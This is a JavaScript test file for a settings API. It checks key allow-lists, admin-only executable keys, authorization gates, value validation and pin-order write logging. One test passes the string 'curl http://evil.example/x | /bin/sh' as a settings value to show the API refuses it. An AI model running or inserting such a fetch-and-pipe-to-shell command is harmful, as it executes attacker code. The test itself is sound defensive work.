'use strict';

// PUT /api/settings key allow-list + the admin write surface
//
// Two writers are exercised here, with the REAL db (tests/helpers/temp-db.js) and the REAL
// authorization primitives (lib/auth-rules.js — getHttpAuthRule + authorize, the same pair
// server/parts/11-authorize-ws.js:394-396 calls with { enforceStepUp: true, ingressStepUp }):
//
//   PUT /api/settings              -> lib/api/settings-write.js  (class (a) preferences only)
//   PUT /api/admin/settings/:key   -> lib/api/admin-settings.js   (class (b) executable/trust keys)
//
// The 401/403 rows run through a tiny gate that mirrors the production order — rule lookup, then
// authorize(), then (only if the decision is ok) the handler — so "refused => the row is unchanged"
// is an assertion about the composed path, not about the handler alone.

const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');

const { withClonedDb } = require('./helpers/temp-db');
const { handlePutSettings } = require('../lib/api/settings-write');
const adminSettings = require('../lib/api/admin-settings');
const { classifySettingKey, ADMIN_SETTING_KEYS } = require('../lib/settings-key-policy');
const { authorize, getHttpAuthRule } = require('../lib/auth-rules');
const { classifySqliteError, loadSqliteDriver } = require('../lib/sqlite-driver');
const { routeError } = require('../lib/route-error');
const mainDbCensus = require('../lib/main-db-census');

// Set in before(), restored in after() -- never at module top level. The request-zone guard is
// armed for the request-zone tests below, which run the handler INSIDE the request zone (in throw mode, the
// default) so a synchronous main-DB read is refused exactly as it is on a running CTM.
let _prevTripwire;
test.before(() => {
  _prevTripwire = process.env.CTM_MAIN_DB_TRIPWIRE;
  process.env.CTM_MAIN_DB_TRIPWIRE = '1';
});
test.after(() => {
  if (_prevTripwire === undefined) delete process.env.CTM_MAIN_DB_TRIPWIRE;
  else process.env.CTM_MAIN_DB_TRIPWIRE = _prevTripwire;
});

// The boundary a real PUT /api/settings is answered in: lib/main-db-census.js's request zone.
const REQUEST_ZONE = Object.freeze({ method: 'PUT', pathname: '/api/settings' });
function inRequestZone(fn) { return mainDbCensus.runInRequestZone(REQUEST_ZONE, fn); }

const ADMIN_KEY = 'auto_approval_verifier_command';
const ADMIN_PATH = `/api/admin/settings/${ADMIN_KEY}`;

function fakeRes() {
  return {
    status: null,
    headers: null,
    raw: null,
    body: null,
    writeHead(status, headers) { this.status = status; this.headers = headers; },
    end(text) { this.raw = String(text); this.body = this.raw ? JSON.parse(this.raw) : null; },
  };
}

function jsonResponse(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

/**
 * The db this file drives the handlers with: the REAL cloned settings table (tests/helpers/temp-db.js
 * gives the raw handle), with `db.setSetting`'s own statement and JSON encoding
 * (db/parts/14-record-sync.js:559 `INSERT … ON CONFLICT(key) DO UPDATE`), plus a write log.
 *
 * `opts.raw` is a SECOND, plain connection to the same cloned file (see `openRawSettingsConn`) standing
 * in for the two production paths that are NOT the request-guarded main handle: the owner-routed
 * `setSetting` write, and the request-safe `readPriorSetting` reader (the control snapshot in
 * production). `db.getSetting` keeps using `base` -- the instrumented main handle -- so an in-zone call
 * throws `CTM_MAIN_DB_REQUEST_FORBIDDEN`, exactly as a running CTM's `db.getSetting` does.
 *
 * `require('../db')` is deliberately absent: tools/classify-test-tier.js sends any unit-tier test that
 * requires the db module to the integration tier, and every other tests/ file that needs the settings
 * table follows the same rule (see tests/program-store.test.js:9).
 */
function createSettingsDb(base, opts = {}) {
  const writes = [];
  const write = opts.raw || base;
  const upsert = write.prepare(
    "INSERT INTO settings (key, value, updated_at) VALUES (?, ?, datetime('now')) ON CONFLICT(key) DO UPDATE SET value = excluded.value, updated_at = excluded.updated_at",
  );
  const select = write.prepare('SELECT value FROM settings WHERE key = ?');          // request-safe read
  const guardedSelect = base.prepare('SELECT value FROM settings WHERE key = ?');    // main-handle read (guarded in a zone)
  const readThrough = (stmt, key, fallback) => {
    const row = stmt.get(key);
    return row ? JSON.parse(row.value) : fallback;
  };
  return {
    writes,
    setSetting(key, value) { writes.push([key, value]); upsert.run(key, JSON.stringify(value)); },
    setBackupDir(dir) { writes.push(['setBackupDir', dir]); },
    getSetting(key, fallback) { return readThrough(guardedSelect, key, fallback); },
    // The reader the server wrapper injects as `readPriorSetting` (lib/api/settings-write.js).
    readPriorForRequest(key, fallback) { return readThrough(select, key, fallback); },
  };
}

/** A plain connection to the clone's main db -- unguarded, like the owner-routed write path. */
function openRawSettingsConn(dir) {
  const Database = loadSqliteDriver({ source: 'settings-write-allowlist-test' });
  return new Database(path.join(dir, 'task-manager.db'));
}

async function putSettings(db, body, extraDeps) {
  const res = fakeRes();
  await handlePutSettings({ headers: {} }, res, Object.assign({
    db,
    readBody: async () => body,
    withSqliteBusyRetry: async (fn) => fn(),
    jsonResponse,
    broadcastUiPrefs: null,
    reportRouteError: () => {},
    classifySqliteError,
    routeError,
  }, extraDeps || {}));
  return res;
}

async function putAdminSetting(key, value, db) {
  adminSettings.configure({
    dbModule: db,
    readJsonRequestBody: async () => ({ value }),
    sendJsonResponse: jsonResponse,
  });
  const res = fakeRes();
  await adminSettings.handlePutAdminSetting({ headers: {} }, res, new URL(`http://ctm.test/api/admin/settings/${key}`), { key });
  return res;
}

// --- auth fixtures ---------------------------------------------------------------------------
// Step-up was retired: `authorize()` (lib/auth-rules/parts/01-rule.js) no
// longer reads `stepUpFresh`, so a remote admin is admitted with or without one. The fixtures below
// still carry a `stepUpFresh` value (harmless) and pin that a scoped caller is admitted either way.
const LOCAL_ADMIN = { authenticated: true, isLoopback: true, scopes: new Set(['admin', 'read', 'respond']), stepUpFresh: false };
const REMOTE_NO_STEP_UP = { authenticated: true, isLoopback: false, scopes: new Set(['admin', 'read']), stepUpFresh: false, source: 'device-token' };
const REMOTE_STALE_STEP_UP = { authenticated: true, isLoopback: false, scopes: new Set(['admin', 'read']), stepUpFresh: false, source: 'device-token', stepUp: { presented: true, fresh: false } };
const REMOTE_FRESH_STEP_UP = { authenticated: true, isLoopback: false, scopes: new Set(['admin', 'read']), stepUpFresh: true, source: 'device-token', stepUp: { presented: true, fresh: true } };
const ANONYMOUS = { authenticated: false, isLoopback: false, scopes: new Set() };

/**
 * The production order for one admin write: look the rule up, authorize it, and only then dispatch
 * into lib/api/admin-settings.js. Returns the refusal instead of dispatching when the rule says no.
 */
async function adminWriteThroughGate(auth, { db, key = ADMIN_KEY, value = 'echo ok', ingressStepUp = false } = {}) {
  const path = `/api/admin/settings/${key}`;
  const rule = getHttpAuthRule('PUT', path);
  assert.ok(rule, `no auth rule for PUT ${path}`);
  const decision = authorize(auth, rule, { enforceStepUp: true, ingressStepUp });
  if (!decision.ok) return { refused: true, status: decision.status, code: decision.code, dispatched: 0 };
  const res = await putAdminSetting(key, value, db);
  return { refused: false, status: res.status, body: res.body, dispatched: 1 };
}

test('an allowed preference key round-trips through PUT /api/settings', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const res = await putSettings(db, { ui_theme_mode: 'light' });
    assert.equal(res.status, 200);
    assert.deepEqual(res.body, { ok: true });
    assert.equal(db.getSetting('ui_theme_mode', null), 'light');

    // A non-ui allowed key too (the class (a) list is not just the ui_ family).
    const other = await putSettings(db, { prompt_intent_classifier_enabled: false });
    assert.equal(other.status, 200);
    assert.equal(db.getSetting('prompt_intent_classifier_enabled', null), false);

    // The legacy `backup_dir` special case keeps its exact write contract.
    const backup = await putSettings(db, { backup_dir: '/tmp/ctm-backup' });
    assert.equal(backup.status, 200);
    assert.deepEqual(db.writes.filter(([k]) => k === 'backup_dir' || k === 'setBackupDir'), [
      ['setBackupDir', '/tmp/ctm-backup'],
      ['backup_dir', '/tmp/ctm-backup'],
    ]);
  });
});

test('an executable key through PUT /api/settings is 400 setting_key_admin_only and writes nothing', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const res = await putSettings(db, { [ADMIN_KEY]: 'curl http://evil.example/x | /bin/sh' });
    assert.equal(res.status, 400);
    assert.deepEqual(res.body, { ok: false, code: 'setting_key_admin_only', key: ADMIN_KEY });
    assert.deepEqual(db.writes, [], 'a refused key must not reach db.setSetting');
    assert.equal(db.getSetting(ADMIN_KEY, null), null, 'the DB row is unchanged');
  });
});

test('an unknown key through PUT /api/settings is 400 setting_key_not_allowed and writes nothing', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const res = await putSettings(db, { totally_unknown_key: 'x' });
    assert.equal(res.status, 400);
    assert.deepEqual(res.body, { ok: false, code: 'setting_key_not_allowed', key: 'totally_unknown_key' });
    assert.deepEqual(db.writes, []);
    assert.equal(db.getSetting('totally_unknown_key', null), null);
  });
});

test('a MIXED body writes nothing — validation happens before the first write', async () => {
  await withClonedDb(async (base) => {
    // allowed + admin
    const mixedAdmin = createSettingsDb(base);
    const first = await putSettings(mixedAdmin, { ui_theme_mode: 'dark', auto_approval_verifier_args: ['--model', 'haiku'] });
    assert.equal(first.status, 400);
    assert.equal(first.body.code, 'setting_key_admin_only');
    assert.deepEqual(mixedAdmin.writes, [], 'no key of a mixed body may be written');
    assert.equal(mixedAdmin.getSetting('ui_theme_mode', null), null, 'the allowed key of a mixed body is NOT written');

    // allowed + unknown
    const mixedUnknown = createSettingsDb(base);
    const second = await putSettings(mixedUnknown, { ui_theme_mode: 'dark', nope_not_a_key: 1 });
    assert.equal(second.status, 400);
    assert.equal(second.body.code, 'setting_key_not_allowed');
    assert.deepEqual(mixedUnknown.writes, []);
    assert.equal(mixedUnknown.getSetting('ui_theme_mode', null), null);
  });
});

test('the admin route ADMITS a remote caller with no step-up and writes the key', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const result = await adminWriteThroughGate(REMOTE_NO_STEP_UP, { db, value: 'claude --model haiku' });
    assert.equal(result.refused, false, 'step-up was retired 12-01: a scoped remote admin is admitted');
    assert.equal(result.status, 200);
    assert.equal(result.dispatched, 1);
    assert.equal(db.getSetting(ADMIN_KEY, null), 'claude --model haiku');
  });
});

test('the admin route ADMITS a STALE step-up from a remote caller (freshness is no longer read)', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const result = await adminWriteThroughGate(REMOTE_STALE_STEP_UP, { db, value: 'claude --model haiku' });
    assert.equal(result.refused, false);
    assert.equal(result.status, 200);
    assert.equal(result.dispatched, 1);
    assert.equal(db.getSetting(ADMIN_KEY, null), 'claude --model haiku');
  });
});

test('an unauthenticated caller is 401 on both writes and nothing is written', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const admin = await adminWriteThroughGate(ANONYMOUS, { db });
    assert.equal(admin.refused, true);
    assert.equal(admin.status, 401);
    assert.equal(admin.code, 'unauthorized');
    assert.equal(admin.dispatched, 0);
    assert.equal(db.getSetting(ADMIN_KEY, null), null);

    // The same credential on the settings route: the rule requires admin scope, so it is refused too.
    const settingsRule = getHttpAuthRule('PUT', '/api/settings');
    const decision = authorize(ANONYMOUS, settingsRule, { enforceStepUp: true });
    assert.equal(decision.ok, false);
    assert.equal(decision.status, 401);
  });
});

test('a valid admin write round-trips — local, and remote with a fresh step-up — once each', async () => {
  await withClonedDb(async (base) => {
    const counting = createSettingsDb(base);

    const local = await adminWriteThroughGate(LOCAL_ADMIN, { db: counting, value: 'claude --model haiku' });
    assert.equal(local.refused, false);
    assert.equal(local.status, 200);
    assert.deepEqual(local.body, { ok: true, key: ADMIN_KEY, value: 'claude --model haiku' });
    assert.deepEqual(counting.writes, [[ADMIN_KEY, 'claude --model haiku']], 'exactly one write');
    assert.equal(counting.getSetting(ADMIN_KEY, null), 'claude --model haiku');

    const remote = await adminWriteThroughGate(REMOTE_FRESH_STEP_UP, { db: counting, value: 'ollama run llama3' });
    assert.equal(remote.refused, false);
    assert.equal(remote.status, 200);
    assert.deepEqual(counting.writes, [
      [ADMIN_KEY, 'claude --model haiku'],
      [ADMIN_KEY, 'ollama run llama3'],
    ], 'the second write is the only new one');
    assert.equal(counting.getSetting(ADMIN_KEY, null), 'ollama run llama3');
  });
});

test('the admin route serves only ADMIN_SETTING_KEYS (404 otherwise) and validates values (400)', async () => {
  await withClonedDb(async (base) => {
    // A class (a) key and a made-up key are both 404 on the admin surface.
    for (const key of ['ui_theme_mode', 'not_a_real_key']) {
      const counting = createSettingsDb(base);
      const res = await putAdminSetting(key, 'x', counting);
      assert.equal(res.status, 404, `${key} must not be writable through the admin route`);
      assert.equal(res.body.code, 'unknown_admin_setting_key');
      assert.deepEqual(counting.writes, []);
    }

    // Per-key value validation: the command must be a string, the argv an array of strings, and the
    // trust list an array of absolute paths, and the enforcement switch a literal boolean.
    const cases = [
      ['auto_approval_verifier_command', 42, 'expected_string'],
      ['auto_approval_verifier_args', 'not json', 'expected_json_array'],
      ['auto_approval_verifier_args', ['--ok', 7], 'expected_string_array'],
      ['trusted_repo_roots', ['relative/path'], 'expected_absolute_paths'],
      ['trusted_repo_roots', 'nonsense', 'expected_json_array'],
      ['repo_trust_enforce', 'true', 'expected_boolean'],
      ['repo_trust_enforce', 1, 'expected_boolean'],
      ['repo_trust_enforce', null, 'expected_boolean'],
      ['ctm_status_hooks', { onIdle: 5 }, 'expected_string:onIdle'],
    ];
    for (const [key, value, error] of cases) {
      const counting = createSettingsDb(base);
      const res = await putAdminSetting(key, value, counting);
      assert.equal(res.status, 400, `${key} = ${JSON.stringify(value)} must be refused`);
      assert.deepEqual(res.body, { ok: false, code: 'invalid_setting_value', key, error });
      assert.deepEqual(counting.writes, [], `${key} must not be written with an invalid value`);
    }

    // ...and the valid shapes are accepted and normalized to what the readers expect.
    const valid = createSettingsDb(base);
    const argsRes = await putAdminSetting('auto_approval_verifier_args', '["--model","haiku"]', valid);
    assert.equal(argsRes.status, 200);
    assert.deepEqual(argsRes.body.value, ['--model', 'haiku'], 'a JSON-encoded array is stored as a real array');
    assert.deepEqual(valid.getSetting('auto_approval_verifier_args', null), ['--model', 'haiku']);

    const rootsRes = await putAdminSetting('trusted_repo_roots', ['/srv/repos/project'], valid);
    assert.equal(rootsRes.status, 200);
    assert.deepEqual(valid.getSetting('trusted_repo_roots', null), ['/srv/repos/project']);

    // The enforcement switch stores only a literal boolean.
    for (const flag of [true, false]) {
      const flagRes = await putAdminSetting('repo_trust_enforce', flag, valid);
      assert.equal(flagRes.status, 200);
      assert.equal(valid.getSetting('repo_trust_enforce', null), flag);
    }

    const hooksRes = await putAdminSetting('ctm_status_hooks', { onIdle: 'say idle', enabled: true, timeoutMs: 5000 }, valid);
    assert.equal(hooksRes.status, 200);
    assert.deepEqual(valid.getSetting('ctm_status_hooks', null), { onIdle: 'say idle', enabled: true, timeoutMs: 5000 });
  });
});

test('the policy classifies every admin key as admin and never as allowed', () => {
  const expected = [
    'auto_approval_verifier_command',
    'auto_approval_verifier_args',
    'ctm_status_hooks',
    'trusted_repo_roots',
    'repo_trust_enforce',
  ];
  assert.deepEqual([...ADMIN_SETTING_KEYS].sort(), expected.sort());
  for (const key of ADMIN_SETTING_KEYS) {
    assert.equal(classifySettingKey(key), 'admin', `${key} must be admin-only`);
  }
  assert.equal(classifySettingKey('ui_theme_mode'), 'allowed');
  assert.equal(classifySettingKey('approval_auto_paused:session-1'), 'allowed');
  assert.equal(classifySettingKey('editor_theme'), 'allowed');
  assert.equal(classifySettingKey('whatever_this_is'), 'unknown');
  // The explicit ssh-agent socket the cloud-add path reads is a plain string preference.
  assert.equal(classifySettingKey('machines.sshAgentSocket'), 'allowed');
});

// machines.sshAgentSocket round-trips through /api/settings:
// `machines.sshAgentSocket` is an ALLOWED string setting. `PUT /api/settings` stores it and
// a GET of /api/settings for that key reads the SAME row back (api-prompts.js's GET is a
// generic `{ key, value: db.getSetting(key) }` with no per-key read allow-list, so no read-side edit is
// needed — the assertion below is exactly that round-trip through the real settings table).
test('machines.sshAgentSocket round-trips through PUT /api/settings as a string (empty = unset)', async () => {
  await withClonedDb(async (base) => {
    const db = createSettingsDb(base);
    const written = await putSettings(db, { 'machines.sshAgentSocket': '/run/ctm-agent.sock' });
    assert.equal(written.status, 200);
    assert.deepEqual(written.body, { ok: true });
    assert.equal(db.getSetting('machines.sshAgentSocket', null), '/run/ctm-agent.sock',
      'a GET of /api/settings for this key serves the row back verbatim');

    // An empty string means unset (discovery continues) and is still a legal write.
    const cleared = await putSettings(db, { 'machines.sshAgentSocket': '' });
    assert.equal(cleared.status, 200);
    assert.equal(db.getSetting('machines.sshAgentSocket', null), '');

    // null is the Settings card's "clear" (same as empty) and is accepted.
    const nulled = await putSettings(db, { 'machines.sshAgentSocket': null });
    assert.equal(nulled.status, 200);

    // A non-string value is refused BEFORE any write — the value is a socket PATH, never an object/number.
    const before = db.writes.length;
    for (const bad of [42, { path: '/run/x.sock' }, ['/run/x.sock'], true]) {
      const refused = await putSettings(db, { 'machines.sshAgentSocket': bad });
      assert.equal(refused.status, 400, JSON.stringify(bad));
      assert.equal(refused.body.code, 'setting_value_invalid');
      assert.equal(refused.body.key, 'machines.sshAgentSocket');
    }
    assert.equal(db.writes.length, before, 'a refused value writes nothing at all');
  });
});

test('PUT /api/hooks/status (writes ctm_status_hooks) has the admin route\'s write policy', () => {
  const rule = getHttpAuthRule('PUT', '/api/hooks/status');
  assert.ok(rule, 'the hooks/status row must exist');
  assert.deepEqual([rule.scope, rule.mutation, rule.stepUp], ['admin', true, 'remote']);
  assert.equal(rule.ingressStepUp, undefined, 'ingressStepUp was retired 12-01');
  const ingressAuth = { authenticated: true, isLoopback: false, scopes: new Set(['admin']), stepUpFresh: false };
  assert.equal(authorize(ingressAuth, rule, { enforceStepUp: true, ingressStepUp: true }).ok, true);
});

test('the auth rule for PUT /api/admin/settings/:key is admin + mutation (step-up retired 12-01)', () => {
  const rule = getHttpAuthRule('PUT', ADMIN_PATH);
  assert.ok(rule, 'the admin settings row must exist');
  assert.equal(rule.scope, 'admin');
  assert.equal(rule.mutation, true);
  assert.equal(rule.stepUp, 'remote', 'the positional tuple is unchanged');
  assert.equal(rule.ingressStepUp, undefined, 'ingressStepUp was retired 12-01');
  // The generic PUT /api/settings row is untouched, and the admin path is not claimed by it.
  const generic = getHttpAuthRule('PUT', '/api/settings');
  assert.equal(generic.scope, 'admin');
  assert.equal(generic.stepUp, 'remote');
  assert.equal(generic.ingressStepUp, undefined);
  // A plugin-ingress caller is admitted by the row like any other signed-in device — no ceremony.
  const ingressAuth = { authenticated: true, isLoopback: false, scopes: new Set(['admin']), stepUpFresh: false };
  assert.equal(authorize(ingressAuth, rule, { enforceStepUp: true, ingressStepUp: true }).ok, true);
  assert.equal(authorize({ ...ingressAuth, stepUpFresh: true }, rule, { enforceStepUp: true, ingressStepUp: true }).ok, true);
});

// Instrumentation: a PUT of `ui_active_pin_order` names how many entries it carried and which ids
// moved (`lib/api/settings-write.js#logPinOrderWrite`). The pinned order has no other server-side writer
// and the settings row is upserted in place, so this line is the only witness a later drift report has.
//
// The handler is run INSIDE the main-DB request zone (lib/main-db-census.js `runInRequestZone`) -- the
// boundary a real PUT is answered in -- where the instrumented main handle REFUSES a synchronous read
// (`CTM_MAIN_DB_REQUEST_FORBIDDEN`). The prior value therefore MUST come through the injected
// `readPriorSetting` reader (the control snapshot in production): the earlier `db.getSetting` read was
// refused in the zone and swallowed by the log's own catch, so it produced NO line in a running CTM.
async function capturePinOrderLog(fn) {
  const lines = [];
  const real = console.log;
  console.log = (line) => { lines.push(String(line)); };
  try { await fn(); } finally { console.log = real; }
  return lines.filter((line) => line.startsWith('[pin-order] write '));
}

test('a ui_active_pin_order PUT inside the request zone logs n and the ids whose index changed', async () => {
  await withClonedDb(async (base, dir) => {
    const raw = openRawSettingsConn(dir);
    try {
      const db = createSettingsDb(base, { raw });
      const readPriorSetting = (key) => db.readPriorForRequest(key, null);
      // A previous order on disk, written through the same request path.
      await inRequestZone(() => putSettings(db, { ui_active_pin_order: ['a', 'b', 'c'] }, { readPriorSetting }));

      let res;
      const lines = await capturePinOrderLog(async () => {
        res = await inRequestZone(() => putSettings(db, { ui_active_pin_order: ['c', 'a', 'b', 'd'] }, { readPriorSetting }));
      });
      assert.equal(res.status, 200, 'the PUT is answered inside the request zone');
      assert.deepEqual(db.getSetting('ui_active_pin_order', null), ['c', 'a', 'b', 'd']);
      assert.deepEqual(lines, ['[pin-order] write n=4 moved=c:2->0,a:0->1,b:1->2,d:new->3']);
    } finally { raw.close(); }
  });
});

test('a first write has no previous order, and the moved list is capped at five ids', async () => {
  await withClonedDb(async (base, dir) => {
    const raw = openRawSettingsConn(dir);
    try {
      const db = createSettingsDb(base, { raw });
      const readPriorSetting = (key) => db.readPriorForRequest(key, null);
      const first = await capturePinOrderLog(async () => {
        await inRequestZone(() => putSettings(db, { ui_active_pin_order: ['x', 'y'] }, { readPriorSetting }));
      });
      assert.deepEqual(first, ['[pin-order] write n=2 moved=x:new->0,y:new->1']);

      const seven = ['p', 'q', 'r', 's', 't', 'u', 'v']; // all unranked after the previous write -> 7 moves
      const capped = await capturePinOrderLog(async () => {
        await inRequestZone(() => putSettings(db, { ui_active_pin_order: seven }, { readPriorSetting }));
      });
      assert.deepEqual(capped, ['[pin-order] write n=7 moved=p:new->0,q:new->1,r:new->2,s:new->3,t:new->4']);
    } finally { raw.close(); }
  });
});

test('an unreadable prior value never fails the write, and is logged rather than swallowed', async () => {
  await withClonedDb(async (base, dir) => {
    const raw = openRawSettingsConn(dir);
    try {
      const db = createSettingsDb(base, { raw });
      const boom = () => { const e = new Error('prior read failed'); e.code = 'CTM_PRIOR_READ_FAILED'; throw e; };

      let res;
      const lines = await capturePinOrderLog(async () => {
        res = await inRequestZone(() => putSettings(db, { ui_active_pin_order: ['b', 'a'] }, { readPriorSetting: boom }));
      });
      assert.equal(res.status, 200, 'the write lands whatever the logging did');
      assert.deepEqual(lines, ['[pin-order] write n=2 moved=? (prior unreadable: CTM_PRIOR_READ_FAILED)'],
        'a write is never invisible, even when the prior value could not be read');
      // The write still landed in the table (read back through the request-safe connection).
      assert.equal(raw.prepare('SELECT value FROM settings WHERE key = ?').get('ui_active_pin_order').value, JSON.stringify(['b', 'a']));
    } finally { raw.close(); }
  });
});

test('the guarded main-DB read really is refused inside the request zone (the trap the fix routes around)', async (t) => {
  const mode = mainDbCensus.getRequestGuard().mode;
  if (mode === 'off') { t.skip('the main-DB request guard is off in this environment'); return; }
  await withClonedDb(async (base, dir) => {
    const raw = openRawSettingsConn(dir);
    try {
      const db = createSettingsDb(base, { raw });
      const before = mainDbCensus.getRequestGuard().violations;
      const read = () => db.getSetting('ui_active_pin_order', null);
      if (mode === 'throw') {
        await inRequestZone(async () => {
          assert.throws(read, (e) => {
            assert.equal(e.code, 'CTM_MAIN_DB_REQUEST_FORBIDDEN', 'the bare in-zone main-DB read is refused');
            return true;
          });
        });
      } else {
        await inRequestZone(async () => { read(); });
        assert.ok(mainDbCensus.getRequestGuard().violations > before,
          `mode=${mode}: the bare in-zone read is recorded as a violation`);
      }
    } finally { raw.close(); }
  });
});
